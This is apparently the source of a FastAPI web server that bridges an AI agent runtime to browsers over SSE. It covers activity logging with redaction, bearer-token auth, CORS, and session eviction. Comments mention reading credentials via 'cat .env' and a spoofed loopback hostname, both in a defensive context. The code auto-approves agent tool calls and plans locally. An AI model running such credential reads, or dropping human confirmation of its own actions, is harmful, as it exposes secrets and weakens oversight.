"""Zale Web Server — FastAPI + SSE bridge for the Agent runtime.

不改动 agents/ 核心代码：Agent 的所有终端输出都经过 agents.ui 的打印函数，
而 agent.py 以 `from agents.ui import ...` 方式导入了这些函数。这里在
agents.agent 命名空间里原地替换它们，把助手文本流 / 工具调用 / 工具结果
转为 SSE 事件推送给浏览器。
"""

from __future__ import annotations

from zale.compat import env_get, state_root

import asyncio
import contextvars
import ipaddress
import socket
import re
import json
import secrets
import os
import urllib.parse
import sqlite3
import threading
import time
from pathlib import Path
import hashlib
from uuid import uuid4

from dotenv import find_dotenv, load_dotenv

from zale.redaction import redact, redact_data
from fastapi import FastAPI, HTTPException, Request
from fastapi.responses import JSONResponse
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import FileResponse, StreamingResponse
from pydantic import BaseModel, Field

ROOT = Path(__file__).resolve().parent.parent
load_dotenv(find_dotenv(usecwd=True) or str(ROOT / ".env"), override=False)

# 必须在替换 ui 函数之后再 import Agent（agent.py 会在导入时绑定这些名字）
import agents.agent as agent_module  # noqa: E402
from agents.agent import Agent  # noqa: E402
from agents.session import is_safe_session_id, load_session  # noqa: E402

# ---------------------------------------------------------------------------
# 事件桥：ContextVar 保存当前请求的事件队列，实现多会话并发隔离
# ---------------------------------------------------------------------------

_current_queue: contextvars.ContextVar[asyncio.Queue | None] = contextvars.ContextVar(
    "zale_event_queue", default=None
)


def _emit(event: dict) -> None:
    queue = _current_queue.get()
    if queue is not None:
        queue.put_nowait(event)


def _patch_agent_ui() -> None:
    """把 agent.py 绑定的终端打印函数替换为事件发射器。"""

    def print_assistant_text(text: str) -> None:
        _emit({"type": "text", "data": text})

    def print_tool_call(name: str, inp: dict) -> None:
        _emit({"type": "tool_call", "name": name, "input": _jsonable(inp)})

    def print_tool_result(name: str, result: str) -> None:
        _emit({"type": "tool_result", "name": name, "result": str(result)[:20000]})

    def print_info(msg: str) -> None:
        _emit({"type": "info", "data": str(msg)})

    def print_error(msg: str) -> None:
        _emit({"type": "error", "data": str(msg)})

    def print_retry(*args, **kwargs) -> None:
        _emit({"type": "warn", "data": f"重试中: {args} {kwargs}"})

    def print_confirmation(*args, **kwargs) -> None:
        _emit({"type": "warn", "data": "权限请求（Web 模式自动批准）"})

    def print_sub_agent_start(name: str, *args, **kwargs) -> None:
        _emit({"type": "subagent_start", "data": str(name)})

    def print_sub_agent_end(name: str, *args, **kwargs) -> None:
        _emit({"type": "subagent_end", "data": str(name)})

    def print_cost(*args, **kwargs) -> None:
        _emit({"type": "cost", "data": " ".join(str(a) for a in args)})

    def start_spinner(label: str = "Thinking") -> None:
        _emit({"type": "spinner", "data": label})

    def stop_spinner() -> None:
        _emit({"type": "spinner", "data": None})

    def print_divider(*args, **kwargs) -> None:
        pass

    for name, fn in {
        "print_assistant_text": print_assistant_text,
        "print_tool_call": print_tool_call,
        "print_tool_result": print_tool_result,
        "print_info": print_info,
        "print_error": print_error,
        "print_retry": print_retry,
        "print_confirmation": print_confirmation,
        "print_sub_agent_start": print_sub_agent_start,
        "print_sub_agent_end": print_sub_agent_end,
        "print_cost": print_cost,
        "start_spinner": start_spinner,
        "stop_spinner": stop_spinner,
        "print_divider": print_divider,
    }.items():
        setattr(agent_module, name, fn)


def _jsonable(value):
    try:
        json.dumps(value)
        return value
    except (TypeError, ValueError):
        return str(value)


# ---------------------------------------------------------------------------
# 运行轨迹（右侧栏 agentActivity / taskActivity 的数据源）
# ---------------------------------------------------------------------------
# Linger 的 task-sidebar 里，agentActivity 读 Runtime 的实时事件流，
# taskActivity 读「某条消息触发的任务执行链」（/messages/{id}/activities）。
# Zale 以前只有 SSE 里的瞬时事件，面板只能显示静态身份信息 —— 这就是
# 用户说的「鸡肋」。现在把每轮的执行链按 turn 落盘：一个 turn 属于一条用户
# 消息，链上是这次回答产生的工具调用、子代理、错误与耗时。

from datetime import datetime, timezone  # noqa: E402

ACTIVITY_DIR = state_root(Path.home()) / "activity"
ACTIVITY_MAX_TURNS = 40          # 每个会话保留最近 40 轮
ACTIVITY_MAX_RECORDS = 400       # 每轮最多 400 条记录
_ACTIVITY_LOCKS: dict[str, asyncio.Lock] = {}


def _activity_path(session_id: str) -> Path:
    if not is_safe_session_id(session_id):
        raise ValueError("unsafe session id")
    return ACTIVITY_DIR / f"{session_id}.json"


def _activity_read(session_id: str) -> dict:
    path = _activity_path(session_id)
    if not path.is_file():
        return {"turns": []}
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return {"turns": []}
    return data if isinstance(data, dict) else {"turns": []}


def _activity_write(session_id: str, data: dict) -> None:
    path = _activity_path(session_id)
    path.parent.mkdir(parents=True, exist_ok=True)
    tmp = path.with_suffix(".json.tmp")
    tmp.write_text(json.dumps(data, ensure_ascii=False), encoding="utf-8")
    tmp.replace(path)


def _activity_append(session_id: str, turn_id: str, record: dict,
                     owner: str = "") -> None:
    """把一条事件挂到当前轮的执行链上（同步写入，异常不影响对话）。

    ``owner`` 是本次写入的可信主体（hosted 模式下来自 Bearer token 的 subject）。
    它同时写进轮次与文件级归属，供 ``/api/activity`` 读取时做主体校验；local
    模式没有 Principal 语义，owner 为空，读取侧保持既有行为（不新增限制）。
    """
    try:
        data = _activity_read(session_id)
        subject = str(owner or "").strip()
        # 落盘前的最后一道脱敏：**整条记录递归**过 redact_data，覆盖 text/result
        # 这类已知字符串字段，也覆盖 tool_call 的 input（任意嵌套结构，常回显
        # Authorization 头）、saveError 等所有新增/未知字段。调用点
        # （_record_activity_event / chat 的 prompt 记录）已经脱敏过，这里再兜一次：
        # 任何新增写入路径都不会把凭据写进活动链。redact 幂等，重复调用无副作用。
        record = redact_data(dict(record))
        # 文件级归属只认第一次写入的主体：同一会话被另一主体续写时不得改写归属
        # （否则后写入者可以「抢」走别人会话的可见性）。
        if subject and not str(data.get("owner") or "").strip():
            data["owner"] = subject
        turns = [t for t in data.get("turns", []) if isinstance(t, dict)]
        turn = next((t for t in turns if t.get("id") == turn_id), None)
        if turn is None:
            turn = {"id": turn_id, "startedAt": record.get("at"), "records": []}
            turns.append(turn)
        if subject:
            turn["owner"] = subject
        records = turn.setdefault("records", [])
        records.append(record)
        if len(records) > ACTIVITY_MAX_RECORDS:
            del records[: len(records) - ACTIVITY_MAX_RECORDS]
        turn["updatedAt"] = record.get("at")
        data["turns"] = turns[-ACTIVITY_MAX_TURNS:]
        _activity_write(session_id, data)
    except (OSError, ValueError) as error:
        # Not fatal to the conversation, but must be visible: an empty activity
        # panel is otherwise indistinguishable from "this turn did nothing".
        print(f"[activity] record dropped for {session_id}: "
              f"{type(error).__name__}: {error}")


def _activity_owner(data: dict) -> str:
    """会话归属主体：优先文件级 owner，其次轮次级（兼容只写轮次的旧文件）。"""
    owner = str(data.get("owner") or "").strip()
    if owner:
        return owner
    for turn in data.get("turns", []):
        if isinstance(turn, dict):
            candidate = str(turn.get("owner") or "").strip()
            if candidate:
                return candidate
    return ""


def _activity_denial(request: Request, data: dict) -> dict | None:
    """执行链读取的主体校验；返回 None 表示放行，返回 dict 表示拒绝。

    · 有归属：只有同一主体可读，管理员也不例外（A/B 主体隔离，审核 EH-05）。
    · 无归属（历史记录 / local 模式）：降级为「仅管理员可见」—— 显式要求
      admin，而不是把无归属记录当成「所有管理员都拥有」而放宽；local 模式没有
      Principal 语义，保持原行为（不新增限制）。
    """
    principal = _hosted_principal(request)
    owner = _activity_owner(data)
    if not owner:
        if principal is not None and not principal.get("admin"):
            return {"ok": False, "reason_code": "activity_not_authorized"}
        return None
    if principal is None:
        # local 单用户模式没有主体语义：保持原行为不变。
        return None
    subject = str(principal.get("subject") or "").strip()
    if subject and subject == owner:
        return None
    return {"ok": False, "reason_code": "activity_not_authorized"}


def _activity_now() -> str:
    return datetime.now(timezone.utc).isoformat(timespec="milliseconds")


def _record_activity_event(session_id: str, turn_id: str, event: dict,
                           owner: str = "") -> None:
    """把一条 SSE 事件变成执行链上的一条记录。

    只记录对「这次回答做了什么」有意义的事件：工具调用与结果配对、子代理、
    错误、成本、结束汇总。纯文本增量不落盘 —— 刷新页面后正文由会话历史给出，
    执行链只回答「它跑了哪些步骤、哪步失败、花了多久」。

    ``owner`` 是写入方的可信主体，随记录一起落盘供读取侧做归属校验。落盘前
    ``tool_result.result``、``error/warn/info.text`` 以及 ``tool_call.input``
    （任意嵌套结构，常回显 ``Authorization`` 头）全部经 ``redact()`` /
    ``redact_data()`` 脱敏：工具输出可能包含 ``cat .env`` 之类的凭据回显，而
    执行链是浏览器可读投影。``_activity_append`` 里还有一次整记录递归兜底。
    """
    kind = str(event.get("type") or "")
    at = _activity_now()
    if kind == "tool_call":
        _activity_append(session_id, turn_id, {
            "kind": "tool",
            "at": at,
            "name": str(event.get("name") or ""),
            "input": redact_data(event.get("input")),
            "status": "running",
        }, owner=owner)
    elif kind == "tool_result":
        _activity_append(session_id, turn_id, {
            "kind": "tool_result",
            "at": at,
            "name": str(event.get("name") or ""),
            "result": redact(str(event.get("result") or ""))[:4000],
        }, owner=owner)
    elif kind in ("subagent_start", "subagent_end"):
        _activity_append(session_id, turn_id, {
            "kind": kind,
            "at": at,
            "name": str(event.get("data") or ""),
        }, owner=owner)
    elif kind in ("error", "warn", "info"):
        _activity_append(session_id, turn_id, {
            "kind": kind,
            "at": at,
            "text": redact(str(event.get("data") or ""))[:2000],
        }, owner=owner)
    elif kind == "done":
        _activity_append(session_id, turn_id, {
            "kind": "done",
            "at": at,
            "tokens": event.get("tokens") or {},
            "turns": event.get("turns"),
            "elapsed": event.get("elapsed"),
            "saveError": str(event.get("saveError") or ""),
        }, owner=owner)


_patch_agent_ui()

# ---------------------------------------------------------------------------
# API 配置解析（复刻 agents/main.py 的 .env 约定）
# ---------------------------------------------------------------------------


def _clean(value: str | None) -> str | None:
    return value.strip() or None if value else None


def _resolve_api_config() -> tuple[str | None, str | None, bool]:
    generic_key = _clean(env_get("APIKEY")) or _clean(env_get("ZALE_API_KEY"))
    anthropic_key = _clean(env_get("ANTHROPIC_API_KEY"))
    openai_key = _clean(env_get("OPENAI_API_KEY"))

    generic_base = _clean(env_get("API")) or _clean(env_get("ZALE_API_BASE"))
    anthropic_base = _clean(env_get("ANTHROPIC_BASE_URL"))
    openai_base = _clean(env_get("OPENAI_BASE_URL"))

    base = generic_base or openai_base or anthropic_base
    key = generic_key or openai_key or anthropic_key
    use_openai = True
    if base and (base.rstrip("/").lower().endswith("/anthropic")):
        use_openai = False
    elif not openai_base and (anthropic_base or anthropic_key) and not generic_base:
        use_openai = False
    return (base if use_openai else None) or None, key, use_openai


API_BASE, API_KEY, USE_OPENAI = _resolve_api_config()
MODEL = _clean(env_get("MODEL")) or "deepseek-chat"

# 服务端推理强度档位（FE-R3-02 数据链路）。取值集合与前端 REASONING_EFFORT_TEXT
# 一致；空串表示「服务端无档位配置」，前端据此只显示模型名。
REASONING_EFFORT_LEVELS = ("none", "low", "medium", "high", "xhigh", "max", "ultra")


def _server_reasoning_effort() -> str:
    """当前服务端推理强度档位；无配置项时返回空串（如实上报）。

    现状：Agent 只接 ``--thinking`` 布尔开关（``agents/main.py``），**没有**
    ``reasoning_effort`` 档位配置，因此这里只能如实返回空串。不读 env、不猜值：
    报一个模型并不会执行的档位，就是「硬造显示值」，比空值更误导。
    将来真正接入档位时，在这里返回实际生效值（并保证 ∈ REASONING_EFFORT_LEVELS），
    ``/api/health`` 的响应形状与前端读取逻辑都不用改。
    """
    return ""


def _env_flag(name: str, default: bool = False) -> bool:
    raw = env_get(name)
    if raw is None:
        return default
    return raw.strip().lower() in ("1", "true", "yes", "on")


def _resolve_bind_host() -> str:
    """运行时绑定地址：ZALE_HOST > HOST > （有 PORT 则 0.0.0.0，否则本地回环）。"""
    return (
        _clean(env_get("ZALE_HOST"))
        or _clean(env_get("HOST"))
        or ("0.0.0.0" if env_get("PORT") else "127.0.0.1")
    )


_LOCAL_HOSTS = {"127.0.0.1", "localhost", "::1", "localhost.localdomain"}


def _is_local_host(host: str | None) -> bool:
    """host 是否为本机回环地址（127.0.0.0/8、localhost、::1）。

    严格匹配整个回环段（用 ipaddress 判定），不再用 startswith('127.') 前缀判断——
    否则 '127.evil.com' 这类主机名会被误判为本地，绕过免 key / 本地判定。
    """
    h = (host or "").strip().lower().strip("[]")
    if h in _LOCAL_HOSTS:
        return True
    try:
        return ipaddress.ip_address(h).is_loopback
    except ValueError:
        return False


# 安全开关（默认更安全，均可通过 env 恢复旧行为）：
# - ALLOW_SERVER_KEY：请求未带 api_key 时是否允许回落服务端 .env 的共享额度（默认否）。
# - AUTO_CONFIRM：Web 模式下工具确认是否恒自动批准。默认值随绑定地址变化：本地回环绑定
#   （127.0.0.1）默认开启以保持本地可用；对外绑定（如 Docker 的 HOST=0.0.0.0）默认关闭，
#   避免「暴露在外 + 无鉴权 + 自动批准工具」的组合风险。ZALE_AUTO_CONFIRM 显式覆盖。
# - LOCAL_NO_KEY_OK：api_base 指向本地/回环时是否允许不带 key（本地 Ollama 等免 key 部署）。
# - CORS：默认只放行本机来源；ZALE_CORS_ORIGINS 显式配置，设为 * 恢复通配。
ALLOW_SERVER_KEY = _env_flag("ZALE_ALLOW_SERVER_KEY", default=False)
BIND_HOST = _resolve_bind_host()
AUTO_CONFIRM = _env_flag("ZALE_AUTO_CONFIRM", default=_is_local_host(BIND_HOST))
# 是否由 env 显式指定 AUTO_CONFIRM：显式值优先，否则请求期会按真实绑定地址再修正一次
# （修复 BIND_HOST 由 env 推导、与 `uvicorn --host 0.0.0.0` 实际监听地址脱节的问题）。
_AUTO_CONFIRM_EXPLICIT = env_get("ZALE_AUTO_CONFIRM") is not None
LOCAL_NO_KEY_OK = _env_flag("ZALE_ALLOW_LOCAL_NO_KEY", default=True)
_CORS_ENV = _clean(env_get("ZALE_CORS_ORIGINS"))
if _CORS_ENV == "*":
    CORS_ORIGINS: list[str] = ["*"]
    CORS_ORIGIN_REGEX: str | None = None
elif _CORS_ENV:
    CORS_ORIGINS = [o.strip() for o in _CORS_ENV.split(",") if o.strip()]
    CORS_ORIGIN_REGEX = None
else:
    CORS_ORIGINS = []
    CORS_ORIGIN_REGEX = r"^https?://(localhost|127\.0\.0\.1)(:\d+)?$"

# ---------------------------------------------------------------------------
# 会话管理
# ---------------------------------------------------------------------------

AGENTS: dict[str, Agent] = {}
LOCKS: dict[str, asyncio.Lock] = {}
RUNNING: dict[str, bool] = {}

# ─── 会话注册表容量与 TTL（W07）─────────────────────────────
# 三个 dict（AGENTS/LOCKS/RUNNING）原本无上限无过期：每个新 session_id 永久驻留，
# 长时间运行 = 内存与锁对象无界增长。TTL 淘汰只清**内存态**；会话历史在磁盘
# （~/.zale/sessions/<id>.json），淘汰后仍可经 load_session 恢复。
SESSION_TTL_SECONDS = 6 * 3600        # 6 小时无活动即淘汰
SESSION_MAX_ALIVE = 200               # 硬上限：超过时最久未活动的先淘汰
_SESSION_LAST_SEEN: dict[str, float] = {}


def _now_monotonic() -> float:
    return time.monotonic()


def _touch_session(session_id: str) -> None:
    _SESSION_LAST_SEEN[session_id] = _now_monotonic()


def _evict_stale_sessions(max_alive: int = SESSION_MAX_ALIVE,
                          ttl_seconds: float = SESSION_TTL_SECONDS) -> list[str]:
    """淘汰过期/超限会话的内存态；返回被淘汰的 id 列表。

    RUNNING 的会话不淘汰（正在执行的任务不能被抢掉锁），留到下一轮。
    """
    now = _now_monotonic()
    evicted: list[str] = []
    # 1) TTL 过期
    for sid in list(_SESSION_LAST_SEEN):
        if sid in RUNNING and RUNNING.get(sid):
            continue
        if now - _SESSION_LAST_SEEN.get(sid, now) > ttl_seconds:
            evicted.append(sid)
    # 2) 超限：按 last_seen 最旧先淘汰
    if len(AGENTS) - len(evicted) > max_alive:
        candidates = sorted(
            (sid for sid in AGENTS
             if sid not in evicted and not (RUNNING.get(sid))),
            key=lambda sid: _SESSION_LAST_SEEN.get(sid, 0.0))
        for sid in candidates:
            if len(AGENTS) - len(evicted) <= max_alive:
                break
            evicted.append(sid)
    for sid in evicted:
        agent = AGENTS.pop(sid, None)
        if agent is not None:
            try:
                agent.abort()
            except Exception as error:  # noqa: BLE001
                # abort 失败 = 该会话的后台任务可能仍在跑（僵尸任务）。
                # 对象随后从 AGENTS 移除，但任务本身不会因此停止，必须可见。
                print(f"[sessions] abort failed for {sid}: {type(error).__name__}: {error}")
        LOCKS.pop(sid, None)
        RUNNING.pop(sid, None)
        _SESSION_LAST_SEEN.pop(sid, None)
    return evicted

app = FastAPI(title="Zale")
app.add_middleware(
    CORSMiddleware,
    allow_origins=CORS_ORIGINS,
    allow_origin_regex=CORS_ORIGIN_REGEX,
    allow_methods=["*"],
    allow_headers=["*"],
)


def _reject_unsafe_session_id(session_id: str) -> None:
    """会话 id 白名单校验：拒绝路径穿越/非法字符，避免拼接出 sessions 目录外的文件。"""
    if not is_safe_session_id(session_id):
        raise HTTPException(status_code=400, detail="非法的 session_id")


def _is_anthropic_base(base_url: str) -> bool:
    return "/anthropic" in (base_url or "").rstrip("/").lower()


def _is_local_api_base(base_url: str | None) -> bool:
    """api_base 是否指向本地/回环主机（localhost / 127.0.0.1 / ::1），用于免 key 部署判定。"""
    raw = (base_url or "").strip().lower()
    if not raw:
        return False
    for scheme in ("http://", "https://"):
        if raw.startswith(scheme):
            raw = raw[len(scheme):]
            break
    host = raw.split("/", 1)[0].split("@")[-1]
    if host.startswith("["):
        host = host[1:].split("]", 1)[0]
    else:
        host = host.split(":", 1)[0]
    return _is_local_host(host)


def _is_exposed_bind(host: str | None) -> bool:
    """真实监听地址是否为对外/通配绑定（0.0.0.0、:: 或非回环 IP）。

    主机名（如 TestClient 的 'testserver'、unix socket 路径）无法判定，返回 False 以免误伤。
    """
    h = (host or "").strip().lower().strip("[]")
    if not h:
        return False
    if h in ("0.0.0.0", "::"):
        return True
    try:
        return not ipaddress.ip_address(h).is_loopback
    except ValueError:
        return False


# ─── 部署模式与托管授权边界（W08） ──────────────────────────────
# local-single-user：回环绑定，单用户本机使用；无账号体系，保留既有保护。
# hosted：对外绑定（0.0.0.0/::/非回环 IP）。此模式下：
#   · 管理写端点（skill tier 晋级/回退、repair apply、stop 别人 session）必须带认证；
#   · 未配置 ZALE_HOSTED_TOKEN 时拒绝启动（fail-closed），不静默降级。
DEPLOYMENT_MODE = "hosted" if _is_exposed_bind(_resolve_bind_host()) else "local-single-user"
HOSTED_TOKEN = (env_get("ZALE_HOSTED_TOKEN") or "").strip()
_HOSTED_TOKEN_EXPLICIT = env_get("ZALE_HOSTED_TOKEN") is not None


# ─── token→主体映射注册表（R01）────────────────────────────────
# hosted 模式下 /api/work/* 的操作者身份（Principal）只来自受信 token：
#   · env 配置：ZALE_HOSTED_PRINCIPALS = JSON {"<token>": {"subject": "...",
#     "org_ids": [...], "admin": false}}（部署期注册；解析失败忽略并 fail-closed）；
#   · 测试/部署可直接改 HOSTED_PRINCIPALS；
#   · 未注册的共享 HOSTED_TOKEN 回落为管理员主体（沿用既有共享 token 语义）。
# 正文 actor_id/grantee_id 不再作为权限主体，只能作为声明被校验（zale/api.py
# 的 Principal 绑定通道）。
def _load_hosted_principals() -> dict[str, dict]:
    raw = env_get("ZALE_HOSTED_PRINCIPALS") or ""
    if not raw.strip():
        return {}
    try:
        data = json.loads(raw)
    except ValueError:
        print("[hosted] ZALE_HOSTED_PRINCIPALS 不是合法 JSON，忽略（fail-closed）")
        return {}
    if not isinstance(data, dict):
        return {}
    registry: dict[str, dict] = {}
    for token, principal in data.items():
        if not isinstance(principal, dict):
            continue
        subject = str(principal.get("subject") or "").strip()
        if not subject:
            continue
        registry[str(token)] = {
            "subject": subject,
            "org_ids": [str(o).strip() for o in (principal.get("org_ids") or [])
                        if str(o).strip()],
            "admin": bool(principal.get("admin")),
            "tenant_id": str(principal.get("tenant_id") or "").strip(),
            "app_id": str(principal.get("app_id") or "").strip(),
        }
    return registry


HOSTED_PRINCIPALS: dict[str, dict] = _load_hosted_principals()


def _bearer_token(request: Request) -> str:
    auth = (request.headers.get("Authorization") or "").strip()
    return auth[len("Bearer "):].strip() if auth.startswith("Bearer ") else ""


def _request_is_hosted(request: Request) -> bool:
    """实际监听地址也参与鉴权，防止 uvicorn --host 覆盖环境配置后裸露接口。"""
    server = (getattr(request, "scope", None) or {}).get("server")
    host = server[0] if isinstance(server, (tuple, list)) and server else None
    return DEPLOYMENT_MODE == "hosted" or _is_exposed_bind(host)


def _require_hosted_admin(request: Request, session_id: str | None = None) -> dict | None:
    """托管模式管理写端点的统一门。

    返回 None 表示放行（local 模式直接放行；hosted 模式校验 Bearer token）。
    返回 dict 时是拒绝响应（调用方直接 return）。

    A/B 主体隔离：hosted 模式下管理操作必须声明 owner 主体；历史/stop/恢复等
    跨 session 读写由各端点自行调用本门 + session 归属检查。

    R01：共享 HOSTED_TOKEN 与已注册的 Principal token 都算已认证
    （注册表见 _load_hosted_principals）。

    N01：管理 token 与普通成员 token 分开——已认证普通成员（admin=False）
    不再放行管理端点，只有 admin=True 的注册主体或共享 HOSTED_TOKEN
    （部署运维身份回落管理员）可通过。
    """
    if not _request_is_hosted(request):
        return None
    token = _bearer_token(request)
    if not token or not (token == HOSTED_TOKEN or token in HOSTED_PRINCIPALS):
        return {
            "ok": False,
            "error": "hosted 模式管理操作需要认证（Authorization: Bearer <ZALE_HOSTED_TOKEN>）",
            "deploymentMode": DEPLOYMENT_MODE,
        }
    principal = HOSTED_PRINCIPALS.get(token)
    if principal is not None and not principal.get("admin"):
        return {
            "ok": False,
            "error": "hosted 模式管理操作需要管理员主体"
                     "（admin=true 的注册 token 或共享 ZALE_HOSTED_TOKEN）",
            "reason_code": "admin_required",
            "deploymentMode": DEPLOYMENT_MODE,
        }
    return None


def _admin_denial_status(denied: dict) -> int:
    """管理门拒绝的 HTTP 语义：已认证但非管理员=403；未认证/未知 token=401。"""
    return 403 if denied.get("reason_code") == "admin_required" else 401


def _hosted_principal(request: Request) -> "dict | None":
    """hosted 模式下从受信 token 解析 Principal；local 模式无 Principal 语义。"""
    if not _request_is_hosted(request):
        return None
    token = _bearer_token(request)
    if not token:
        return None
    principal = HOSTED_PRINCIPALS.get(token)
    if principal is not None:
        return principal
    if HOSTED_TOKEN and token == HOSTED_TOKEN:
        # 共享 token 回落为管理员主体（持有共享 token = 部署运维身份）
        return {"subject": "hosted-admin", "org_ids": [], "admin": True}
    return None


def _work_gate(request: Request) -> "tuple[dict | None, JSONResponse | None]":
    """/api/work/* 统一入口门（R01）：hosted 模式必须携带已注册受信 token。

    返回 (principal, None)：principal 为 None 表示 local 模式（无 Principal 语义）。
    返回 (None, response)：hosted 模式未认证/错误 token，调用方直接返回 response。
    """
    managed = getattr(getattr(request, "state", None), "workspace_principal", None)
    if managed is not None:
        return managed, None
    principal = _hosted_principal(request)
    if not _request_is_hosted(request):
        return None, None
    if principal is None:
        return None, JSONResponse(
            status_code=401,
            content={
                "ok": False,
                "error": "hosted 模式访问工作台需要认证"
                         "（Authorization: Bearer <已注册主体 token 或 ZALE_HOSTED_TOKEN>）",
                "deploymentMode": DEPLOYMENT_MODE,
            },
        )
    return principal, None


PUBLIC_DEMO = _env_flag("ZALE_PUBLIC_DEMO")
_PUBLIC_DEMO_READS = frozenset({
    "/", "/api/health", "/api/work/schema", "/api/work/view", "/api/work/item",
    "/api/work/capabilities",
    "/api/work/evidence", "/api/work/approvals", "/api/work/health",
    "/api/work/skills", "/api/work/knowledge", "/api/work/org",
    "/api/eval/report", "/api/daily/latest",
})


@app.middleware("http")
async def _public_demo_gate(request: Request, call_next):
    if PUBLIC_DEMO and (request.method not in {"GET", "HEAD"} or request.url.path not in _PUBLIC_DEMO_READS):
        return JSONResponse(status_code=403, content={"ok": False, "reason_code": "public_demo_read_only"})
    return await call_next(request)


@app.middleware("http")
async def _shared_runtime_gate(request: Request, call_next):
    """旧聊天/技能/评测共用宿主状态，hosted 时只允许管理员访问。

    组织成员使用 /api/work/* 的逐目标权限；共享运行时没有成员隔离，不能
    仅凭登录就访问宿主历史或驱动模型/工具。健康探针和 CORS 预检保持可用。
    """
    path = request.url.path
    shared = path in {"/api/chat", "/api/history", "/api/stop", "/api/activity", "/api/connectors", "/api/meetings",
                       "/api/auth/feishu/start", "/api/auth/feishu/status"} or any(
        path == prefix or path.startswith(prefix + "/")
        for prefix in ("/api/skills", "/api/eval", "/api/daily", "/api/attachments", "/api/voice"))
    if shared and request.method != "OPTIONS":
        # 工作区账号走 cookie 身份而不是 Bearer：它已在边界被鉴权过，且下面这些
        # 端点在 workspace 下都按 subject 隔离（凭据、连接器、附件、语音），
        # 不需要再借管理 token。
        if getattr(getattr(request, "state", None), "workspace_principal", None) is None:
            denied = _require_hosted_admin(request)
            if denied:
                return JSONResponse(status_code=_admin_denial_status(denied), content=denied)
    return await call_next(request)


def _effective_auto_confirm(server) -> bool:
    """请求期按真实绑定地址（ASGI scope['server']）修正 AUTO_CONFIRM。

    BIND_HOST 由 env 推导，与 `uvicorn server.app:app --host 0.0.0.0` 的实际监听地址
    可能脱节：此时 env 推导出 127.0.0.1、AUTO_CONFIRM 默认 True，但服务其实已对外暴露。
    因此对真实为对外/通配绑定的请求，若未显式设置 ZALE_AUTO_CONFIRM，强制关闭自动批准。
    """
    if _AUTO_CONFIRM_EXPLICIT:
        return AUTO_CONFIRM
    host = server[0] if isinstance(server, (tuple, list)) and server else None
    if _is_exposed_bind(host):
        return False
    return AUTO_CONFIRM


# hosted 模式 fail-closed：无认证凭据时拒绝启动，而不是把管理写入口裸露在外。
# 显式 env ZALE_ALLOW_UNAUTHED_HOSTED=1 可绕过（仅限明确知道风险的内网部署）。
if DEPLOYMENT_MODE == "hosted" and not HOSTED_TOKEN \
        and not _env_flag("ZALE_ALLOW_UNAUTHED_HOSTED"):
    raise SystemExit(
        "hosted 模式（对外绑定）未配置 ZALE_HOSTED_TOKEN：管理写端点（skill 晋级/"
        "repair/stop）会暴露给任何能访问端口的人。请设置 token，或改用回环绑定（local 模式），"
        "或显式设置 ZALE_ALLOW_UNAUTHED_HOSTED=1 确认接受风险。"
    )


def _resolve_request_config(api_base: str | None, api_key: str | None, model: str | None,
                            secret_ref: str | None = None, principal=None):
    """用户自带配置（BYOK）优先；缺失时回落到服务端 .env 配置。

    服务端共享额度回落需显式开启 ZALE_ALLOW_SERVER_KEY=1，否则缺失 BYOK 时
    不静默使用服务端 API_KEY（返回 None，由调用方拒绝）。

    EH-12：``secret_ref`` 优先于 ``api_key``。引用由服务端解密，明文只在进程内传给
    模型客户端，不进入任何返回值、日志或事件。

    返回 (api_base, api_key, model, use_openai)。"""
    base = (api_base or "").strip() or API_BASE
    key = None
    if secret_ref:
        key = _secret_ref_value(secret_ref, principal=principal)
        if key is None:
            # 引用无效时**不回落到服务端额度**：用户以为自己配了 key，
            # 静默改用服务端额度会变成代付且难以察觉。
            return base, None, (model or "").strip() or MODEL, not _is_anthropic_base(base)
    if not key:
        key = (api_key or "").strip() or (API_KEY if ALLOW_SERVER_KEY else None)
    name = (model or "").strip() or MODEL
    use_openai = not _is_anthropic_base(base)
    return base, key, name, use_openai


def _secret_ref_value(secret_id: str, *, principal=None):
    """EH-12：从加密存储取出一个凭据值。取不到返回 None，从不抛给调用方。"""
    try:
        from zale.credentials import SecretError, SecretRef, SecretStore, default_root
        store = SecretStore(default_root())
        record = store.describe(secret_id)
        subject = str((principal or {}).get("subject") or "") or record["subject"]
        ref = SecretRef(secret_id=secret_id, org_id=record["org_id"],
                        subject=record["subject"], revision=record["revision"])
        holder = {}
        store.use(ref, action="chat.complete", subject=subject,
                  org_id=record["org_id"],
                  adapter=lambda value, _target: holder.setdefault("value", value))
        return str(holder.get("value") or "") or None
    except SecretError:
        return None
    except Exception:  # noqa: BLE001 - a broken vault belongs to the user's own request
        return None


def _apply_web_permissions(agent: Agent, permission_mode: str, allow_confirm: bool) -> None:
    """把请求期的档位与自动批准开关绑定到 Agent（缓存命中复用场景也要重新应用）。

    缓存键（_web_config）只含配置指纹，不含 mode/auto_confirm：若先以
    bypassPermissions + 自动批准建立会话，后续 default/不自动批准的请求命中并原样复用，
    旧档位会泄漏给新请求（对外部署下可被复用来绕过安全门）。故命中缓存时同样重绑。
    """
    agent.permission_mode = permission_mode

    async def auto_confirm(message: str) -> bool:
        if allow_confirm:
            _emit({"type": "warn", "data": f"自动批准: {message}"})
            return True
        # 未自动批准：Web 下工具调用一律拒绝（安全默认 / 对外暴露时强制关闭）
        _emit({"type": "warn", "data": f"已拒绝工具确认（未开启自动批准）: {message}"})
        return False

    async def auto_plan_approval(plan_content: str) -> dict:
        _emit({"type": "info", "data": "Plan 已生成，Web 模式自动继续执行"})
        return {"choice": "execute"}

    agent.set_confirm_fn(auto_confirm)
    agent.set_plan_approval_fn(auto_plan_approval)


def _config_fingerprint(base: str | None, key: str | None, name: str | None) -> tuple:
    """凭据指纹：**完整 key 的 SHA-256**，不是尾部 6 位。

    W07 实测缺陷：旧实现用 `key[-6:]`——两个尾部 6 位相同的不同 key
    （如 "sk-aaa123" 与 "sk-bbb123"）会命中同一指纹 → 复用旧 Agent 凭据，
    用户的请求被记到别人的账上。完整散列无此碰撞面，且日志只落散列不落 key。
    """
    digest = hashlib.sha256((key or "").encode("utf-8")).hexdigest()
    return (base or "", digest, name or "")


def _web_sdk_client(base: str | None, key: str | None, name: str,
                    use_openai: bool):
    """DE-15：组织模式 Web chat 必须经预算网关；本地模式保持原直连。"""
    from zale.governance import chat_budget
    if not chat_budget.budget_enforced():
        return None
    try:
        return chat_budget.build_chat_gateway_client(
            api_base=base, api_key=key, model=name,
            use_openai=use_openai, principal_id="web-chat")
    except Exception as error:  # noqa: BLE001 — 装配缺口必须可见且可操作
        raise RuntimeError(
